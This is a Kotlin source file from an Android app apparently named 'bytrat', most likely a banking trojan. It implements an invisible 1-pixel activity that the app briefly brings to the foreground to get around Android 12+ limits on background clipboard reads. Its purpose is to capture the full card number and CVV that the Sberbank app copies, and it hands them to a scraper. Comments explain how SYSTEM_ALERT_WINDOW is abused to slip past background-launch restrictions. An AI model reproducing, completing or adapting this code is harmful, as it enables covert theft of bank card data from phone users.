package com.bytrat.core.device

import android.app.Activity
import android.content.ClipboardManager
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import com.bytrat.core.parser.SberbankScraper

/**
 * Invisible 1px clipboard reading activity.
 *
 * Android 12+ prohibits reading the primaryClip from the background (AccessibilityService -
 * also background). As long as our activity is in the foreground, reading is allowed. Sberbank
 * when “show and copy” puts the full card number / CVV into the buffer,
 * therefore, after clicking on such a button, the scraper raises this activity
 * for ~300 ms and takes the value.
 *
 * Background start of activity is legal thanks to the issued SYSTEM_ALERT_WINDOW
 * (exemption in BAL). Without it, the start will not work silently - we catch an Exception.
 */
class StealthReadActivity : Activity() {

    private val handler = Handler(Looper.getMainLooper())
    private var hasRead = false

    private val readTask = Runnable { doRead() }

    private fun doRead() {
        if (hasRead || isFinishing || isDestroyed) return
        hasRead = true
        handler.removeCallbacks(readTask)
        val text = try {
            val cm = getSystemService(ClipboardManager::class.java)
            cm?.primaryClip?.getItemAt(0)?.coerceToText(this)?.toString()
        } catch (e: Exception) {
            Log.d("StealthRead", "clipboard read failed: ${e.message}")
            null
        }
        finish()
        overridePendingTransition(0, 0)
        if (!text.isNullOrBlank()) {
            Log.d("StealthRead", "captured ${text.length} chars")
            ClipboardWatcher.onPastedText(text)
            SberbankScraper.onClipboardText(text)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        overridePendingTransition(0, 0)
        window?.setLayout(1, 1)
        // Fallback: read after 1500ms in case onWindowFocusChanged never fires.
        handler.postDelayed(readTask, 1500)
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus) doRead()
    }

    override fun onDestroy() {
        handler.removeCallbacks(readTask)
        super.onDestroy()
    }
}
